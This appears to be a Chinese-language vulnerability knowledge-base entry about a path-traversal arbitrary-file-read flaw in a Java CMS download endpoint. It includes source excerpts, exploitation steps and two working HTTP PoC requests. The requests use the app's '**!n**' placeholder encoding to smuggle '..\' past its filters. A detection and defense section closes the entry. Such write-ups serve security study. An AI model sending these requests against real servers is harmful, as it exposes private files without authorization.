---
id: web-generic-file-inclusion-java-token-decode-traversal-download
title: Java CMS 下载接口 decodeFromWeb 还原 ..\：自研占位编码 + 反斜杠穿越读取 Web 目录外任意文件
type: scenario
domain: web
path: web/generic/file-inclusion
technique: decodefromweb-token-backslash-traversal-download
tags:
- web
- java
- file-inclusion
- path-traversal
- arbitrary-file-read
- encoding-bypass
- windows
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V888
  verified_at: '2026-11-17T03:46:43+08:00'
  notes: 已对照原文22张图片核对：img/14 replaceString 表确认 **!4**→..、**!11**→\、**!8**→<、**!9**→>、**!10**→|、**!20**→/**/（**!5**/**!7**/**!17** 被注释）；img/15 downloadResFile 控制器对 entry/downFileInfo 均 decodeFromWeb；img/16 校验只查 ../、..%2f、..%5c、WEB-INF；img/17/18 用 downFileInfo=block**!11****!4****!11**1.txt 下载到 1.txt 的 zip；img/19/20 用 entry 占位链+downFileInfo=e0m.txt 下载得到 e0m.txt 的 zip。已修正原稿把占位符写成 **$**n**$** 的错误（源码与抓包均为 **!n**）。未验证点：zip 内 e0m.txt 是否确为 D:\e0m.txt（依赖作者自述）。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-java-token-decode-traversal-download/
draft: false
kb_aliases:
- decodeFromWeb 路径穿越
- 占位编码绕过全局过滤
- 反斜杠 ..\\ 绕过 ../ 检查
- downloadResFile 任意文件下载
- Java CMS 任意文件读取
---

## 一句话结论

Java CMS 的后台下载接口 `POST /resources/downloadResFile.do` 把 `entry`（路径）与 `downFileInfo`（文件名）先经 `SystemSafeCharUtil.decodeFromWeb()` 解码再拼接；应用自身的安全字符占位编码（如编号 4→`..`、11→`\`）会被还原成 `..\`，而全局过滤器只拦字面量 `../`、接口校验只查 `../`/`..%2f`/`..%5c`/`WEB-INF`，不检查反斜杠形式，于是按应用的编码规则自行构造占位符即可穿越到 Web 目录外读取任意文件（案例读到上级 1.txt 与 `D:\e0m.txt`）。

## 原理

- 接口入口：
  ```java
  @RequestMapping(value="/downloadResFile.do", method={RequestMethod.POST})
  public ModelAndView downloadResFile(HttpServletRequest request, HttpServletResponse response) {
      Map params = ServletUtil.getRequestInfo(request);
      String entry = SystemSafeCharUtil.decodeFromWeb((String)params.get("entry"));
      String fileEntry = SystemSafeCharUtil.decodeFromWeb((String)params.get("downFileInfo"));
      ...
      if(siteBean == null || !SecuritySessionKeeper.getSecuritySession().isManager()) return null;
  ```
  `entry` 表示目录、`downFileInfo` 表示文件名，二者都先解码后使用。
- 应用有一套自研“安全字符”占位编码：危险字符在入库/传输时被替换为 `**!n**` 形式的编号，使用时由 `decodeFromWeb` 还原。编号表（源码可见）包括 `**!4**`→`..`、`**!11**`→`\`、`**!8**`→`<`、`**!9**`→`>`、`**!10**`→`|`、`**!20**`→`/**/` 等，其中 `/` 的映射在源码里被注释掉，说明实际只还原反斜杠路径。
- 路径拼接与校验：
  ```java
  String endEntry = StringUtil.replaceString(entry, SPLIT_CHAR, File.separator, false, false);
  if((endEntry.indexOf("../") != -1) || (endEntry.indexOf("..%2f") != -1)
     || (endEntry.indexOf("..%5c") != -1) || (endEntry.indexOf("WEB-INF") != -1)) return "";
  fullPath = rootPath + endEntry;
  if((fullPath.indexOf("../") != -1) || (fullPath.indexOf("..%2f") != -1)
     || (fullPath.indexOf("..%5c") != -1) || (fullPath.indexOf("WEB-INF") != -1)) return "";
  ```
  校验只覆盖正斜杠及 URL 编码形态，`..\`（字面反斜杠）不在黑名单；Windows 上 `..\` 与 `../` 等价，因此解码出的反斜杠穿越直接通过。
- 全局过滤器同样只拦字面量 `../`，攻击者提交的是 `**!4**`/`**!11**` 之类占位符文本，前端过滤阶段看不到危险字符；真正的 `..\` 在 `decodeFromWeb` 之后才出现，此时已进入业务逻辑。
- 两处绕过叠加：占位编码过全局过滤 + 反斜杠过接口自身检查。案例中 `entry=*template`（`*` 会被替换为系统分隔符）配合 `downFileInfo=block` + 占位符 `..\` + `1.txt`，读到模板目录上层的 1.txt；进一步用更长的 `..\` 占位链把 `entry` 抬到盘符根，再以 `downFileInfo=e0m.txt` 读取 `D:\e0m.txt`，响应把文件打包成 zip 附件返回。

## 触发条件

- 后端存在按参数拼接路径的文件下载/读取接口，参数经应用自研的 `decodeFromWeb`（或同名占位编码）解码。
- 全局过滤器只按字面量过滤 `../` 等危险串，未覆盖应用私有编码。
- 路径检查只匹配 `../`/`..%2f`/`..%5c`，未处理 `..\`，且运行在 Windows（反斜杠为合法分隔符）。
- 攻击者具备接口所需登录态（案例为后台 manager）。

## 利用步骤

1. 审计或抓包定位下载接口与参数：`entry`（目录）与 `downFileInfo`（文件名），确认二者都经过 `decodeFromWeb`。
2. 阅读应用安全字符编码表（`SystemSafeCharUtil`/`replaceString` 的编号映射），确定 `..`、`\`、路径分隔符对应的占位编号。
3. 先读 Web 目录内文件验证解码生效：`entry=*template`，`downFileInfo=block` + `..\` 占位 + `1.txt`，得到压缩包附件。
4. 构造盘符穿越：`entry` 用多组 `..\` 占位从 Web 根向上退到 `D:\`（或目标盘），`downFileInfo` 填目标文件名（如 `e0m.txt`）。
5. 下载并解压响应附件（`Content-Disposition: attachment; filename=demo_...zip`），得到 `D:\e0m.txt` 内容，确认跳出 Web 目录。

## PoC

```http
POST /resources/downloadResFile.do?entry=*template HTTP/1.1
Host: target:8081
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<manager session>

downFileInfo=block**!11****!4****!11**1.txt&_sys_jtop_token_key_=<token>
```

```http
POST /resources/downloadResFile.do?entry=*template**!11****!4****!11****!11****!4****!11**<继续交替的 **!11****!4** 链> HTTP/1.1
Host: target:8081
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=<manager session>

downFileInfo=e0m.txt&_sys_jtop_token_key_=<token>
```

```text
解码语义（按源码编号表）：编号 4 → ".."，编号 11 → "\"
即 downFileInfo 中的占位串最终还原为  block\..\1.txt
响应：HTTP/1.1 200，Content-Disposition: attachment; filename=demo_2021-08-18_...zip
     压缩包内即读取到的文件（1.txt / D:\e0m.txt）
```

> 占位符形态为 `**!n**`（源码 replaceString 表与 Burp 抓包一致，如 `**!11**`→`\`、`**!4**`→`..`）；核心是提交编号而非危险字符本身。

## 变体与关联

- 变体：其它使用 `decodeFromWeb`/自定义转义表的参数（图片、附件、模板目录）同样可以先提交占位符再由业务解码，思路可迁移到文件读取、路径拼接、SQL 片段等所有“解码后使用”的 sink。
- 变体：反斜杠穿越在 Windows 上天然可用；Linux 上需要 `/`，若 `/` 的映射未被禁用则同样成立。
- 关联：[[web-generic-file-inclusion-extattrs-filename-traversal-download]]——下载接口按资源记录路径读取任意文件。
- 关联：[[web-generic-file-inclusion-whir-ezoffice-down-jsp-download-ftp]]——Java OA 下载接口 name/path 穿越。
- 关联：[[web-generic-file-inclusion-java-token-decode-traversal-delete]]——同一套占位编码绕过用于删除接口。
- 边界：接口校验补上 `..\`、归一化路径后判断是否越出根目录、或禁用私有编码还原时失效。

## 检测与防御

- 路径参数先规范化（`getCanonicalPath`）再校验必须位于允许根目录内，同时覆盖 `/`、`\`、URL 编码与私有占位编码，在解码后再校验。
- 不要在安全过滤之后把客户端可控的占位符还原成危险字符；下载/删除接口改用 ID 映射到服务端记录，不接收路径。
- 检测：参数中出现 `**!` 占位编号、`..\`、`..%5c`；下载接口返回 zip 且文件名异常；同一会话大量下载非业务目录文件。
